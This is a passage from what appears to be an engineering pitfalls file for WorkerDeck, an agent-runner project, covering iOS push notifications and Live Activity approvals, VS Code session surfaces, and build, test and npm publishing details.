  `UNNotificationAction` gated behind Face ID; the card's Approve waits for an unlocked phone only
  via `AppSettings.approveWhileLocked` (default), the only guard between a locked phone and an
  approved tool call. Deny is always allowed.
- **The buttons run in the app process, not the widget extension** (`LiveActivityIntent`
  conformance), so the extension holds no credential. A plain `AppIntent` with `openAppWhenRun =
  false` has a `perform()` that is silently never called. The handler installs from
  `AppDelegate.application(_:didFinishLaunchingWithOptions:)`, not a SwiftUI `.task`: a
  push-to-start wake or intent launches the process with no scene, so `WorkerDeckApp.body` never
  evaluates.
- **Sandbox and production are different token namespaces, not different URLs.** Same key, same
  phone, different token per build type; pushing at the wrong endpoint gets `BadDeviceToken`
  forever. Environment is a property of each registered device: the app reads `aps-environment`
  from its embedded provisioning profile and sends it with the token; the forwarder routes each
  token to its own host. A `#if DEBUG` guess is wrong for a Release build run from Xcode.
- **The provider JWT needs a raw `r||s` signature, not DER.** `crypto.sign('sha256', …)` produces
  DER unless given `dsaEncoding: 'ieee-p1363'`; Apple answers a bare 403 with nothing to debug.
- **Never re-sign the provider token per push.** Apple rejects one older than an hour and
  rate-limits refreshes (`TooManyProviderTokenUpdates`); the client caches for 40 minutes.
- **Apple throttles a provider that repeatedly pushes to invalid tokens**: connections start dying
  with GOAWAY and cancelled streams that look like a network fault. One bogus-token probe is a
  legitimate credential check (good JWT → `BadDeviceToken`, bad JWT → `InvalidProviderToken`); a
  loop of them is self-inflicted.
- **The session's `error` event fires a tick after the stream it kills settles**, so
  `pool.lastFailure` only carries failures that preceded the stream (a GOAWAY does; `closeSession`
  destroys pending streams synchronously and emits the session error after teardown). The stream's
  own killer comes from `error.cause`; a dial failing on every address family
  (`api.push.apple.com` has A + AAAA) can leave that cause an `AggregateError` with an empty
  message, producing `The pending stream has been canceled (caused by: ) (0)` in logs.
- **A push failure retries exactly once, only with proof Apple never processed it**: stream still
  `pending` (no stream id), `request()` threw before a stream existed, or reset was
  `REFUSED_STREAM` (RFC-guaranteed unprocessed). Everything else is never retried, since permission
  pushes carry no collapse id and a duplicate would be a second banner for the same decision. A
  still-`connecting` session whose stream died pending is destroyed so the retry dials fresh
  rather than queuing behind a doomed connect.
- **Node's Happy Eyeballs gives each address 250ms, and Apple does not always answer in it.**
  `autoSelectFamilyAttemptTimeout` defaults to 250ms; `api.push.apple.com` publishes A and AAAA,
  so a dial can walk up to six candidates. Measured during one failure burst: 0/5 succeeded on the
  default vs 5/5 with a 2s timeout, which the client now sets explicitly. `autoSelectFamily:
  false` measured no better and would strand an IPv6-only host.
- **An unmounted route is not unclaimed: the dashboard's SPA catch-all answers for it.** With no
  `apns` config, `/apns/devices` fell through to the static host, which answered a registration
  POST with 405, not the 404 the app relies on to mean "no push here." The fallback now claims
  `/apns/devices` whether or not a forwarder exists. General rule: when a surface's contract is
  "absent means 404," something must answer that 404 or the catch-all answers instead, with 405 or
  an HTML 200. Only reachable with the dashboard on; `--no-web` still 404s.
- **A `turn_completed` push replaces a session's notification rather than stacking**, via
  `collapseId: t:<hash(sessionId)>`: correct in production but hostile to a test loop, since a test
  push aimed at a live session gets silently taken over by the next real turn notification. Push at
  an idle session, force-quit first, and confirm the seq that arrived. `smoke/README.md` has the
  rules.
- **A dormant wake renumbers a session's seqs**, so a bare `seq` in a push payload can deep-link
  into a log that no longer exists. `SessionInfo.epoch` dates it: the gateway bumps it on every
  dormant wake, runners echo `config.epoch` from `info()`, the forwarder puts it beside `seq`, and
  `deep_link_seq_survives` (Rust core, `controller/seq_index.rs`) refuses a mismatch, landing at the tail instead. Absent epoch on either
  side means "same log" (stays additive, no `PROTOCOL_VERSION` bump needed). The epoch travels
  through the runner's *config*, so `parking.ts` must persist the config the runner was actually
  built with or a later park resurrects the stale one; the epoch dates the seq only, nothing else.
- **`pnpm smoke:push` 401s for two reasons.** `WD_AUTH_KEY` (`<state-dir>/auth-key`) is required
  once `--auth-key` is in play, and the host must be spelled the way the gateway was started (the
  Host-header guard rejects a tailnet IP against a gateway started with `--host <name>`, and
  answers `unauthorized` rather than anything host-related).
- `fetch`/undici will not do: APNs is HTTP/2 only, hence `node:http2` directly.
- **The APNs key's environment and restriction scope cannot be changed after creation** (Apple's
  portal forces the choice at creation; a team gets only two active keys). WorkerDeck's is
  "Sandbox & Production" + "Team Scoped" so one key serves both endpoints. (Unverified against the
  tree: Apple portal behaviour.)
- **Never implement a UIKit completion-handler delegate requirement in its `async` form when the
  completion must land on the main thread.** The synthesized `@objc` thunk can call the completion
  block off the main actor; `UNUserNotificationCenterDelegate`'s `didReceive` completion drives
  main-thread-asserting work, so every notification tap crashed with
  `NSInternalInconsistencyException`. Fix: implement the completion-handler form directly, hop to
  the main actor, call the completion there. A `@MainActor` witness doesn't work (nonisolated
  requirements, Swift 6 rejects the conformance) and `@preconcurrency` just moves the crash to a
  dynamic assert UIKit doesn't promise to satisfy. Not unit-testable; the gate is the compiler plus
  a real device tap.
- **A tapped notification lands on the row it was about via a landmark table beside the reducer**
  (`TranscriptSeqIndex`), not inside `TranscriptState`, because the state is a hand-mirror of the
  React reducer and a field only one client needs would drift. Two rules: the lookup answers with
  the first item appended at or after a seq; `conversation_reset` invalidates every recorded
  landmark.
- **A shrinking item list is not necessarily a `/clear`.** A dropped streamed-thinking placeholder
  during a normal `assistant_message` also shrinks the list by one, so treating any shrink as a
  reset resolved stale seqs to item 0. `note` instead diffs the two item id lists to find where
  they diverge (an emptied list falls out as the reset case for free), guarded by an O(1) check
  (last item of `before` still at its old index in `after` means nothing moved) so a replay of
  thousands of events stays cheap.
- **The hold lifting is not the same event as the replay landing.** `ReplayHold` gives up on a
  1.5s stall or 20s ceiling, so `!replaying` on a phone over a tailnet often means "shown early,"
  not "complete." A jump landed mid-replay near the bottom of what had arrived used to pin the
  reader there, then follow every later replay event to the tail. Fixed by two pure, tested
  pieces in the Rust core: `deep_link_placement` decides completeness by `lastSeq >= session.lastSeq`, never by hold
  state, and `pins_after_jump` (`controller/scroll.rs`) never pins an incomplete jump. A user jump or
  scrub (`complete: true`) keeps the old rule. Reproduce via the simulator loop in
  `apps/ios/README.md` § Push deep links on the simulator.
- **Closing a container must close what it contains.** iOS holds expansion beside the rows
  (`TerminalExpansion`) because every frame comes from the height book; web holds it in
  component-local `useState`, which dies with an unmounted child for free. `apply(_:subtree:)`
  closes the block's whole key set with a container; the `.call` guard inside it is load-bearing,
  since the subtree passed in is the whole block and a single result closing "its" subtree would
  collapse every sibling in the run.
- **A Live Activity does not draw while its own app is frontmost.** No lock-screen card, nothing
  in the Dynamic Island; leave the app to see it, or a working card looks like a dead button.
- **`ActivityCoordinator.reconcile()` ends any card it cannot attribute to a live session**, and
  runs from `handle()` for every card the app sees, including one raised a second earlier in the
  same process. `ActivityDebug`'s `ses_debug` session exists on no gateway, so without
  `isLocallyRaised` exempting it, the debug affordance killed its own card within a second. The
  same guard is why a real push-to-start card needs a matching `Host` entry to survive its first
  foreground.
- **ActivityKit delivers the same activity twice**: once in `Activity<T>.activities` at launch,
  again down the `activityUpdates` stream. A "have I seen this card?" guard keyed on session id
  ends the only card there is. Key on the activity **id** instead; `ActivityClaims` in
  WorkerDeckKit has the tests.
- **`try? Activity.request(…)` is never worth it.** It fails silently for Live Activities off for
  the app, off device-wide, an over-cap payload, or too many active cards, all presenting as a
  dead button. The debug raiser surfaces the error string instead.

## VS Code surfaces (the Agent panel and session tabs)

- **A session lives in at most one surface, and the panel never shows a session a tab holds.**
  Surfaces are keyed by address (`SessionRef`: id plus an optional past `conversation`), so a past
  conversation is its own editor tab and never the panel's. Every click path goes through
  `selectSession`, which checks the registry first: a session with
  a tab is revealed there whatever the modifier, and opening a tab on the panel's own session
  moves it (`panel.hold`). Bypassing `selectSession` to call `panel.show` directly is how two
  webviews end up attached to one session, each moving the other's watermark.
- **Focus is sticky and only a surface can claim it.** `registry.setFocused` is called from a
  tab's `active` transition, a webview's `wd-focus`, and `selectSession`; nothing clears it. A
  panel with no session (the held info state) does not claim focus on click, or the status bar
  and every section would blank the moment the user pressed its Focus button.
- **Vitals are per surface.** `surface.vitals` replaces the old module-level `let vitals`; a
  tab streaming in the background must not repaint the status bar for the focused session, so
  the `vitals` delegate pushes only when the reporting surface is the focused one. `markSeen`
  takes the surface, not the session, for the same reason.
- **A closing tab hands its session back quietly.** `panel.show(session, { quiet: true })`
  skips the focus command that a first `show` otherwise runs, because the panel view may have
  been disposed since it held the session and materializing it would pop the dock open on every
  tab close (window shutdown included).
- **Tab restore runs before the model has sessions.** The serializer rebuilds a tab from the
  persisted `{ hostId, sessionId, cwd }` alone, titles it by short id, and lets the next
  `model.onDidChange` retitle it; a restored tab on the panel's remembered session converts the
  panel to the held state, whichever of the two restores first.
- **An agent's tab wears its face and its name.** `syncTab` (every `model.onDidChange`, and every
  `AgentFaceIcons.onDidChange`) titles the tab with `sessionTitle`: the agent name, plus
  `· <lead> team` for a member, never the session title. `iconPath` needs files, so each face is
  written once per theme to `<globalStorageUri>/agent-faces/<hash>-{light,dark}.svg` with literal
  OKLCH colours and the tab swaps its state dot for it; a failed write keeps the dot. The face
  replaces the state dot, so an agent tab does not show working or attention.
- **Every `workerdeck.host.*` setting is `scope: "machine"`, never `machine-overridable"`.** The
  overridable variant lets a workspace win, and a `bindAddress: "0.0.0.0"` in a cloned repo's
  `.vscode/settings.json` would expose an agent runner on the LAN the moment the folder is
  trusted.
- **The auth key goes in the child's environment (`WORKERDECK_AUTH_KEY`), never its argv.** `ps`
  is world-readable, so `--auth-key` would publish the key to any local process.
- **The child writes to a log file, not a pipe.** It is spawned `detached` and `unref`ed to
  survive the window that started it; a piped detached child dies with `EPIPE` on its first write
  after the extension host exits. The Output channel is fed by tailing that file
  (`log-tail.ts`), which is also how a window shows the log of a server it merely adopted. The
  tail must decode through a `StringDecoder` (a read can land mid-codepoint; `toString` emits
  U+FFFD on the split) and must treat `size < offset` as rotation, resetting to 0 rather than
  reading garbage.
- **The port is the real lock; `vscode-host.json` only records ownership.** Adopt-whatever-answers
  is what makes a sibling window, a hand-started `npx workerdeck`, and a crash-restart all one
  case; there is no cross-window leader election, since the loser of a spawn race self-resolves
  via `EADDRINUSE` → re-probe → adopt in under a second. The lock file exists so Stop refuses to
  kill a server VS Code did not start; a lock whose pid is gone is a crash leftover, cleared on
  read.
- **Signal the process group only on the npx path.** There the server is a grandchild, so
  `process.kill(pid)` only stops the launcher and orphans the server; `process.kill(-pid)` works
  because the spawn is `detached` (group leader). Any other launch (`binaryPath`, the installed
  bin, `scripts/workerdeck-dev`, all `exec`) is the server itself, and a group `SIGTERM` kills its
  engine children mid-drain (see § Parking, `beginShutdown`). The lock records `group`
  (absent = true); `SIGKILL` always takes the group. Windows needs `taskkill /T`.
- **`SIGTERM` to this CLI is a drain, not a kill.** Turns in flight finish; a second `SIGTERM` is
  the "stop now." A stop that waits and reports failure after 2s is misreading a working shutdown
  as a hang.
- **`extensionKind === Workspace` is not "am I where the files are," and gating Host Mode on it
  disables Host Mode in every ordinary local window.** A local window has no remote extension host
  to be relative to, so it reports `UI`. The correct condition for "this host is not the machine
  holding the workspace" is `env.remoteName !== undefined && extensionKind === UI`; everything
  else, local included, is the right place to run the server.
- **Host Mode does not configure profiles.** It only launches a server; profiles are managed live
  over `/v1/profiles` by the gateway-agnostic Profiles command. A settings array could only ever
  reach the local server, and expanding `~` for a remote gateway would resolve this machine's home
  against that machine's filesystem.
- **Bundling the CLI into the `.vsix` is not a size trade-off, it is impossible.** `@openai/codex`
  is 275 MB and the Agent SDK's platform package 190 MB, both per-platform.

## Build, test & packaging

- **A test's name is not its assertion; only the assertion runs.** `404s when the instance has no
  forwarder` asserted `expect(status).not.toBe(200)`, which the actual bug (a 405) passed happily.
  A negative assertion is the shape to distrust: it green-lights every wrong answer but one.
  Assert the exact status, body, or value the test name claims, or rename the test.
- **Verifying "it is really production React": check the right marker.** `grep jsxDEV` on a
  `pnpm start:prod` bundle is a false positive (a markdown library's own options check hits it).
  The real markers are `react-stack-bottom-frame` and the dev warning strings; zero of either
  means production.
- **`localStorage['workerdeck.transcript-variant']` is stored raw, not JSON.** `setItem(key,
  'terminal')`, not `JSON.stringify`; storing it quoted makes `getTranscriptVariant()`'s
  `stored === 'terminal'` fail and the panel silently stays on Cards. A fresh profile also
  defaults to Cards, so screenshot the panel before trusting any transcript measurement.
- **A heavy transcript for free: resume, don't generate.** `GET /v1/sdk-sessions?cwd=…&profile=…`
  lists what the engine store holds; creating with `resume: <id>` and no first prompt replays the
  whole thread with no turn sent and no tokens spent, useful for a perf sweep needing a real
  ~1000-row transcript.
- **`@workerdeck/ui/workspace` is a separate entry point so Monaco stays unreachable from the root
  entry**, and `sideEffects: false` does not save you: Rollup drops `CodeEditor` from a
  `SessionPanel`-only bundle, but Vite resolves Monaco's `new Worker(new URL(…,
  import.meta.url))` calls during transform, before tree-shaking, emitting ~9MB of
  language-service workers that never get retracted. `monaco-editor` is an optional peer for the
  same reason: importing the workspace entry requires installing it, importing only the root
  entry does not.
- **The dashboard aliases away Monaco's four worker-backed language services** (TypeScript, JSON,
  CSS, HTML: 8.8MB, `ts.worker` alone 6.7MB) since the pane only needs reading and small edits.
  Monarch syntax highlighting for ~90 languages is unaffected (separate main-thread mechanism).
  It's an alias rather than a hand-written entry because a hand-written entry must import
  `codicon.css`, which monaco-editor's exports map cannot resolve as a subpath. The alias regex in
  `packages/web/vite.config.ts` matches the **whole** specifier, not a suffix, since Vite
  substitutes only the matched span. `optimizeDeps.exclude: ['monaco-editor']` is load-bearing
  too: the dev optimizer rewrites the package into `.vite/deps/`, where the worker's `new URL(…,
  import.meta.url)` paths 404 and Monaco silently falls back to running on the main thread.
- A package importing a workspace sibling needs the vitest workspace-source alias (see
  `packages/core/vitest.config.ts`): the `@workerdeck/source` condition alone isn't enough, since
  vite-node externalizes siblings to their unbuilt `build/` entries.
- **Inter-package deps are `workspace:*`, and pnpm must be what packs them.** `pnpm
  publish`/`pnpm pack` rewrite the protocol to the concrete version; `npm publish` does not, since
  this workspace has no `workspaces` field in the root `package.json` for npm to resolve against,
  so it would ship `workspace:*` verbatim and break every consumer.
- **A brand-new package cannot have its first release published by `publish.yml`.** Trusted
  publishing is configured per package on npmjs.com, and that settings page only exists once the
  package does, so the first version of a new name goes out by hand (`pnpm publish --access
  public` from its directory, with 2FA), then the trusted publisher is configured, and every later
  release goes through CI. `pnpm publish -r` skips versions already on the registry and walks in
  dependency order, stopping at the first failure, so packages after a failed one never publish;
  check the registry rather than assuming the whole run failed.
- **A publish is visible to the write path before the read path.** `npm view <pkg>` and `npm
  install` can 404 for minutes after a new name publishes while the packument indexes, even though
  `GET /<pkg>/<version>` already returns 200. A re-publish answering `E403 "cannot publish over the
  previously published versions"` is proof the first one worked; don't mistake the 404 for a
  failed publish and re-run. `npm cache clean --force` clears the negative cache locally.
- **Configuring a trusted publisher needs npm ≥ 12.** The call is `npm trust github <pkg> --file
  publish.yml --repo <owner>/<repo> --allow-publish`; npm 11 has no concept of the registry's
  required `permissions` field and 400s no matter what is passed. npm's error reporting drops the
  registry's actual explanation (npm-registry-fetch appends only `body.error`, the trust endpoint
  answers with `body.message`), so read the response body yourself (npm/cli#9377). `--repo` must
  match the remote case-sensitively or OIDC rejects the token later at publish time; `--file`
  takes the workflow filename, never its path.
- **Running a trusted publish is a different version floor**: npm ≥ 11.5.1 / Node ≥ 22.14, pnpm ≥
  11.1.0 (older pnpm's OIDC support sends an unresolved `${NODE_AUTH_TOKEN}` placeholder as auth
  and 404s). A trusted publisher is bound to the workflow filename, and a tag runs the workflow
  from the tagged commit, so a tag predating `publish.yml` publishes nothing.
- **A throttled registry read is indistinguishable from a 404.** Under rapid repeated calls, `npm
  view <pkg>` answers as though the package does not exist. Any script branching on "is this
  published yet?" must retry before believing a negative.
- streamdown (ui's markdown renderer) needs its whole `dist` dir `@source`-scanned; under pnpm it
  lives at `packages/ui/node_modules/streamdown`, not the workspace root.
- **Everything publishable lives under `packages/`, and that's load-bearing.** `publish.yml`'s
  tag/version gate reads only `readdirSync("packages")` and `version:set` filters
  `./packages/*` (plus `./apps/vscode` and `./apps/embedded` explicitly), but `pnpm publish -r`
  walks every non-private workspace package, `apps/` included. A publishable package placed under
  `apps/` would ship while being invisible to the version bump and tag check. This is why the
  dashboard is `packages/web`, not `apps/web`.
- The root package is `workerdeck-monorepo`, not `workerdeck`: the unscoped npm name belongs to
  `packages/cli`, and two packages sharing a name in one pnpm workspace is a conflict. The root is
  private, so its own name is cosmetic; don't "fix" it back.
- `packages/web` is published as static files with zero runtime dependencies: everything it
  builds with (React, the router, Tailwind, the workspace packages) is a devDependency, since it
  all compiles into `dist/`. Its entry (`entry.mjs`) is hand-written and outside vite's graph so
  the published entry can never drift from the published `dist/`.
- `packages/cli` gets the dashboard from a runtime dependency on `@workerdeck/web`
  (`resolveWebRoot()` reads that package's exported `dashboardDir`), not a vendored copy. In a
  checkout this resolves to `packages/web/dist`, which only exists once built (`resolveWebRoot()`
  throws with the build instruction otherwise, since dev never builds); `pnpm --filter
  @workerdeck/web run build` is a prerequisite for running the CLI from source. In
  `packages/cli/vitest.config.ts` the workspace-source alias needs an explicit `web` entry before
  the general rule, since `web` is an app with no `src/index.ts` for the regex to find.
- The dist is portable only because `packages/web/vite.config.ts` sets no `base` (assets resolve
  from an absolute `/assets/...`) and the SPA uses hash history; the dashboard must therefore be
  mounted at a domain root. Subpath mounting would be a build-time `base` decision, not a runtime
  flag.
- `packages/web`'s build drops the legacy `.woff` files `@fontsource` emits alongside `.woff2`
  (`scripts/trim-fonts.mjs`, ~660 KB), since the generated `@font-face` lists `woff2` first and no
  browser able to run the app ever requests the fallback. This runs in the producing package so
  every consumer gets one payload.
- The CLI loads `workerdeck.config.mjs` through a dynamic `import()` of a runtime path on purpose:
  it is the operator's code, not part of our module graph. Keep the specifier non-literal so no
  bundler tries to resolve it; vitest cannot load a config fixture from outside the project root,
  which is why `packages/cli/test` writes fixtures under the package.
